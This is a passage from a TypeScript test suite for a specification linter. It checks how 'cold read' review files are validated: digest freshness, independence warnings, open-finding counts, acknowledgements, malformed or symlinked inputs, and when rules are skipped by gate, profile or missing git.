    });

    it("a plan that names no command needs no command set at commands_ref, as for spec-gate digest", async () => {
      const { repo, c0 } = await specWith({
        plan: validFiles()["testplan.yaml"]!,
        ref: (c0) => c0,
      });
      expect(await repo.sh("ls-tree", "-r", "--name-only", c0)).not.toContain(
        "commands.yaml",
      );
      expect(coldErrors(lintIn(repo, DEFAULT, FINAL))).toEqual([]);
    });
  });

  describe("independent: false is a warning, not an error", () => {
    it("a fresh cold read that says independent: false passes with a warning that cannot be acknowledged", async () => {
      const { repo } = await specWith({ independent: false });
      const report = lintIn(repo, DEFAULT, FINAL);
      expect(coldErrors(report)).toEqual([]);
      expect(report.ok).toBe(true);
      expect(ofRule(report, "coldread-not-independent")).toEqual([
        expect.objectContaining({
          level: "warning",
          file: COLDREAD_FILE,
          path: "frontmatter.independent",
          code: "coldread-not-independent",
        }),
      ]);
      expect(report.counts.warnings).toBe(1);
      // strict fails on it
      const strict = lintIn(repo, DEFAULT, { final: true, strict: true });
      expect(strict.ok).toBe(false);
    });

    it("independent: true raises no warning", async () => {
      const { repo } = await specWith();
      expect(
        ofRule(lintIn(repo, DEFAULT, FINAL), "coldread-not-independent"),
      ).toEqual([]);
    });

    it("an ack for it is an error: the rule cannot be acknowledged", async () => {
      const { repo } = await specWith(
        { independent: false },
        {
          [`${SPEC_REL}/acks.yaml`]:
            '- rule: "coldread-not-independent"\n  id: "x"\n  reason: "r"\n',
        },
      );
      const report = lintIn(repo, DEFAULT, FINAL);
      expect(report.errors.map((f) => f.rule)).toContain("ack-invalid");
    });

    it("both a stale digest and independent: false are reported", async () => {
      const { repo } = await specWith(
        { fresh: false },
        {
          [COLDREAD_REL]: coldreadText("sha256:" + "0".repeat(64), false),
        },
      );
      const report = lintIn(repo, DEFAULT, FINAL);
      expect(coldErrors(report).map((f) => f.code)).toEqual(["coldread-stale"]);
      expect(
        ofRule(report, "coldread-not-independent").map((f) => f.code),
      ).toEqual(["coldread-not-independent"]);
    });
  });

  describe("coldread-outcome: the counts the cold read says the loop ended with", () => {
    /** A fresh cold read whose outcome frontmatter is `front`, written into the work tree. */
    async function withOutcome(front: string): Promise<Repo> {
      const { repo } = await specWith({ fresh: false });
      const file = path.join(repo.spec, COLDREAD_FILE);
      fs.mkdirSync(path.dirname(file), { recursive: true });
      fs.writeFileSync(file, outcomeText(computeSpecDigest(repo.spec), front));
      return repo;
    }

    const outcomeOf = (r: LintReport) => ofRule(r, "coldread-outcome");

    it("open medium 2 at round 2: a warning naming the counts and the round", async () => {
      const repo = await withOutcome(
        "round: 2\nopen:\n  high: 0\n  medium: 2\n",
      );
      const report = lintIn(repo, DEFAULT, FINAL);
      expect(coldErrors(report)).toEqual([]);
      expect(outcomeOf(report)).toEqual([
        expect.objectContaining({
          level: "warning",
          file: COLDREAD_FILE,
          path: "frontmatter.open",
          code: "coldread-outcome-open",
          id: "open",
          message: expect.stringMatching(/round 2.*\(high 0, medium 2\)/),
        }),
      ]);
      expect(report.counts.warnings).toBe(1);
      expect(report.ok).toBe(true);
    });

    it("open high 1 at the third read, the cap: the message says the loop ended there with open findings", async () => {
      const repo = await withOutcome(
        "round: 3\nopen:\n  high: 1\n  medium: 0\n",
      );
      const report = lintIn(repo, DEFAULT, FINAL);
      expect(outcomeOf(report)).toEqual([
        expect.objectContaining({
          level: "warning",
          file: COLDREAD_FILE,
          code: "coldread-outcome-cap",
          message: expect.stringMatching(
            /round 3.*cap of 3.*open findings still open/,
          ),
        }),
      ]);
    });

    it("both keys present and nothing open: no finding", async () => {
      const repo = await withOutcome(
        "round: 1\nopen:\n  high: 0\n  medium: 0\n",
      );
      const report = lintIn(repo, DEFAULT, FINAL);
      expect(outcomeOf(report)).toEqual([]);
      expect(report.counts.warnings).toBe(0);
      expect(report.ok).toBe(true);
    });

    // Both keys must be there to judge the loop: a missing one says the
    // counts are unknown, whatever the other one holds.
    for (const [title, front, named] of [
      ["neither key", "", "round and open are missing"],
      ["round without open", "round: 2\n", "open is missing"],
      [
        "open without round",
        "open:\n  high: 1\n  medium: 0\n",
        "round is missing",
      ],
    ] as [string, string, string][]) {
      it(`${title}: the finding says the open counts are unknown`, async () => {
        const repo = await withOutcome(front);
        const report = lintIn(repo, DEFAULT, FINAL);
        expect(outcomeOf(report)).toEqual([
          expect.objectContaining({
            level: "warning",
            file: COLDREAD_FILE,
            path: "frontmatter",
            code: "coldread-outcome-unknown",
            id: "open",
            message: expect.stringContaining(named),
          }),
        ]);
      });
    }

    it("an ack with id open acknowledges the warning", async () => {
      const repo = await withOutcome(
        "round: 2\nopen:\n  high: 0\n  medium: 2\n",
      );
      fs.writeFileSync(
        path.join(repo.spec, "acks.yaml"),
        '- rule: "coldread-outcome"\n  id: "open"\n  reason: "accepted by the approver"\n',
      );
      const report = lintIn(repo, DEFAULT, FINAL);
      expect(outcomeOf(report)).toEqual([]);
      expect(report.acked.map((f) => [f.rule, f.id])).toEqual([
        ["coldread-outcome", "open"],
      ]);
      expect(report.counts.acked).toBe(1);
    });

    it("in probe mode the probe cold read carries the outcome", async () => {
      const { repo, c0, c1 } = await plainHistory();
      await repo.commit(
        specFiles({ base: c1, ref: c0, plan: STATIC_PLAN }),
        "spec",
      );
      const probe = path.join(repo.dir, "probe", "commands.yaml");
      fs.mkdirSync(path.dirname(probe), { recursive: true });
      fs.writeFileSync(probe, COMMANDS_OK);
      const file = path.join(repo.spec, "review", "coldread.probe.md");
      fs.mkdirSync(path.dirname(file), { recursive: true });
      fs.writeFileSync(file, coldreadText("sha256:" + "0".repeat(64)));
      const first = lintIn(repo, DEFAULT, {
        final: true,
        probeCommands: probe,
      });
      const stale = ofRule(first, "coldread")[0]!;
      expect(stale.code).toBe("coldread-stale");
      const digest = stale.message.match(
        /current normative layer has digest (sha256:[0-9a-f]{64})/,
      )?.[1];
      expect(digest).toMatch(/^sha256:[0-9a-f]{64}$/);
      fs.writeFileSync(
        file,
        outcomeText(digest!, "round: 1\nopen:\n  high: 0\n  medium: 1\n"),
      );
      const report = lintIn(repo, DEFAULT, {
        final: true,
        probeCommands: probe,
      });
      expect(ofRule(report, "coldread")).toEqual([]);
      expect(ofRule(report, "coldread-outcome")).toEqual([
        expect.objectContaining({
          file: "review/coldread.probe.md",
          code: "coldread-outcome-open",
          message: expect.stringContaining("medium 1"),
        }),
      ]);
    });
  });

  describe("a file the reader refuses, or that does not parse, is the loader's finding and the rule skips", () => {
    const skipped = (r: LintReport) => skipReasonOf(r, "coldread");

    it("a link", async () => {
      const { repo } = await specWith({}, { [COLDREAD_REL]: null });
      fs.mkdirSync(path.join(repo.spec, "review"), { recursive: true });
      fs.writeFileSync(path.join(repo.spec, "elsewhere.md"), "x\n");
      fs.symlinkSync(
        path.join(repo.spec, "elsewhere.md"),
        path.join(repo.spec, COLDREAD_FILE),
      );
      const report = lintIn(repo, DEFAULT, FINAL);
      expect(report.errors.filter((f) => f.rule === "file")).toEqual([
        expect.objectContaining({
          file: COLDREAD_FILE,
          code: "input-not-regular",
        }),
      ]);
      expect(skipped(report)).toBe("input-failed");
      expect(coldErrors(report)).toEqual([]);
      expect(report.ok).toBe(false);
    });

    it("review/ itself is a link", async () => {
      const { repo } = await specWith({}, { [COLDREAD_REL]: null });
      fs.mkdirSync(path.join(repo.spec, "real"), { recursive: true });
      fs.writeFileSync(
        path.join(repo.spec, "real", "coldread.md"),
        coldreadText("sha256:" + "0".repeat(64)),
      );
      fs.rmSync(path.join(repo.spec, "review"), {
        recursive: true,
        force: true,
      });
      fs.symlinkSync(
        path.join(repo.spec, "real"),
        path.join(repo.spec, "review"),
      );
      const report = lintIn(repo, DEFAULT, FINAL);
      expect(report.errors.filter((f) => f.rule === "file")).toEqual([
        expect.objectContaining({ code: "input-not-regular" }),
      ]);
      expect(skipped(report)).toBe("input-failed");
    });

    it("a directory where the file should be", async () => {
      const { repo } = await specWith({}, { [COLDREAD_REL]: null });
      fs.mkdirSync(path.join(repo.spec, COLDREAD_FILE), { recursive: true });
      const report = lintIn(repo, DEFAULT, FINAL);
      expect(report.errors.filter((f) => f.rule === "file")).toEqual([
        expect.objectContaining({ code: "input-not-regular" }),
      ]);
      expect(skipped(report)).toBe("input-failed");
    });

    it("too large and not UTF-8", async () => {
      const { repo } = await specWith();
      const file = path.join(repo.spec, COLDREAD_FILE);
      fs.writeFileSync(file, Buffer.alloc(4 * 1024 * 1024 + 1, 0x61));
      let report = lintIn(repo, DEFAULT, FINAL);
      expect(report.errors.filter((f) => f.rule === "file")).toEqual([
        expect.objectContaining({ code: "input-too-large" }),
      ]);
      expect(skipped(report)).toBe("input-failed");
      fs.writeFileSync(file, Buffer.from([0x2d, 0xff, 0xfe]));
      report = lintIn(repo, DEFAULT, FINAL);
      expect(report.errors.filter((f) => f.rule === "file")).toEqual([
        expect.objectContaining({ code: "input-not-utf8" }),
      ]);
      expect(skipped(report)).toBe("input-failed");
    });

    const bad: [string, string][] = [
      ["no frontmatter", "No findings.\n"],
      ["an unterminated frontmatter", "---\ndigest: x\n"],
      [
        "an unknown key",
        `---\ndigest: sha256:${"0".repeat(64)}\nindependent: true\nreader: x\n---\n`,
      ],
      ["a missing key", `---\ndigest: sha256:${"0".repeat(64)}\n---\n`],
      [
        "an upper-case digest",
        `---\ndigest: sha256:${"A".repeat(64)}\nindependent: true\n---\n`,
      ],
      [
        "a short digest",
        `---\ndigest: sha256:${"0".repeat(63)}\nindependent: true\n---\n`,
      ],
      [
        "a digest without its prefix",
        `---\ndigest: ${"0".repeat(64)}\nindependent: true\n---\n`,
      ],
      [
        "a digest that is too long",
        `---\ndigest: sha256:${TOO_LONG}0\nindependent: true\n---\n`,
      ],
      [
        "independent as text",
        `---\ndigest: sha256:${"0".repeat(64)}\nindependent: "yes"\n---\n`,
      ],
    ];
    for (const [title, text] of bad) {
      it(`${title}: a format error`, async () => {
        const { repo } = await specWith();
        fs.writeFileSync(path.join(repo.spec, COLDREAD_FILE), text);
        const report = lintIn(repo, DEFAULT, FINAL);
        const formats = report.errors.filter((f) => f.rule === "format");
        expect(formats.length, title).toBeGreaterThan(0);
        expect(formats.every((f) => f.file === COLDREAD_FILE)).toBe(true);
        expect(skipped(report)).toBe("input-failed");
        expect(coldErrors(report)).toEqual([]);
        expect(report.ok).toBe(false);
      });
    }
  });

  describe("where the rule does not apply", () => {
    it("a draft that is not final and has no cold read: not evaluated (gate)", async () => {
      const { repo } = await specWith({ fresh: false });
      const report = lintIn(repo, DEFAULT);
      expect(skipReasonOf(report, "coldread")).toBe("gate");
      expect(skipReasonOf(report, "coldread-not-independent")).toBe("gate");
      expect(skipReasonOf(report, "coldread-outcome")).toBe("gate");
      expect(coldErrors(report)).toEqual([]);
    });

    // The rules are skipped, the loader is not: a cold read that is there
    // must parse, in every profile and every status.
    const NO_FRONTMATTER = "No findings.\n";
    const formatErrors = (r: LintReport) =>
      r.errors
        .filter((f) => f.rule === "format")
        .map((f) => ({ file: f.file, code: f.code }));

    it("a draft that is not final with a malformed cold read: the rules are skipped (gate), the file is a format error", async () => {
      const { repo } = await specWith({ fresh: false });
      fs.mkdirSync(path.join(repo.spec, "review"), { recursive: true });
      fs.writeFileSync(path.join(repo.spec, COLDREAD_FILE), NO_FRONTMATTER);
      const report = lintIn(repo, DEFAULT);
      expect(skipReasonOf(report, "coldread")).toBe("gate");
      expect(coldErrors(report)).toEqual([]);
      expect(formatErrors(report)).toEqual([
        { file: COLDREAD_FILE, code: "missing-frontmatter" },
      ]);
      expect(report.ok).toBe(false);
    });

    it("the light profile with a malformed cold read: the rules are skipped (profile), the file is a format error", async () => {
      const { repo } = await specWith({ fresh: false });
      fs.rmSync(path.join(repo.spec, "triage.json"));
      fs.mkdirSync(path.join(repo.spec, "review"), { recursive: true });
      fs.writeFileSync(path.join(repo.spec, COLDREAD_FILE), NO_FRONTMATTER);
      const report = lintIn(repo, DEFAULT, { final: true, profile: "light" });
      expect(skipReasonOf(report, "coldread")).toBe("profile");
      expect(coldErrors(report)).toEqual([]);
      expect(formatErrors(report)).toEqual([
        { file: COLDREAD_FILE, code: "missing-frontmatter" },
      ]);
      expect(report.ok).toBe(false);
    });

    it("a proposed spec without --final is judged: the status opens the gate", async () => {
      const { repo } = await specWith({ fresh: false });
      const specFile = path.join(repo.spec, "spec.md");
      fs.writeFileSync(
        specFile,
        fs
          .readFileSync(specFile, "utf8")
          .replace("status: draft", "status: proposed"),
      );
      const report = lintIn(repo, DEFAULT);
      expect(coldErrors(report).map((f) => f.code)).toEqual([
        "coldread-missing",
      ]);
    });

    it("the light profile has no cold read, final or not", async () => {
      const { repo } = await specWith({ fresh: false });
      fs.rmSync(path.join(repo.spec, "triage.json"));
      const report = lintIn(repo, DEFAULT, { final: true, profile: "light" });
      expect(skipReasonOf(report, "coldread")).toBe("profile");
      expect(skipReasonOf(report, "coldread-not-independent")).toBe("profile");
      expect(skipReasonOf(report, "coldread-outcome")).toBe("profile");
      expect(coldErrors(report)).toEqual([]);
    });

    it("no git inputs: skipped no-git, and under --final that is a rule-skipped error, never a pass", async () => {
      const { repo } = await specWith();
      const plain = lintIn(repo, undefined);
      expect(skipReasonOf(plain, "coldread")).toBe("gate");
      const final = lintIn(repo, undefined, FINAL);
      expect(skipReasonOf(final, "coldread")).toBe("no-git");
      expect(
        ofRule(final, "rule-skipped").filter((f) => f.id === "coldread"),
      ).toEqual([expect.objectContaining({ code: "no-git" })]);
      expect(final.ok).toBe(false);
    });
  });
});

describe("rule coverage guard", () => {
  it("every rule that needs git has a passing and a failing case in this file", () => {
    expect(missingGitCases(RULES)).toEqual([]);
  });

  it("the guard fails for a needsGit rule that has neither", () => {
    const fake: RuleDef = {
      id: "fake-git-rule",
      level: "error",
      profiles: ["full"],
      gated: false,
      ackable: false,
      needsGit: true,
      summary: "fake",
      needs: [],
    };
    expect(missingGitCases([fake])).toEqual([
      "fake-git-rule: pass",
      "fake-git-rule: fail",
    ]);
    const seen = new Map([["fake-git-rule", new Set(["pass" as const])]]);
    expect(missingGitCases([fake], seen)).toEqual(["fake-git-rule: fail"]);
  });

  it("a rule that does not need git is not asked for cases", () => {
    const plain: RuleDef = {
      id: "plain-rule",
      level: "error",
      profiles: ["full"],
      gated: false,
      ackable: false,
      summary: "plain",
      needs: [],
    };
    expect(missingGitCases([plain])).toEqual([]);
  });
});
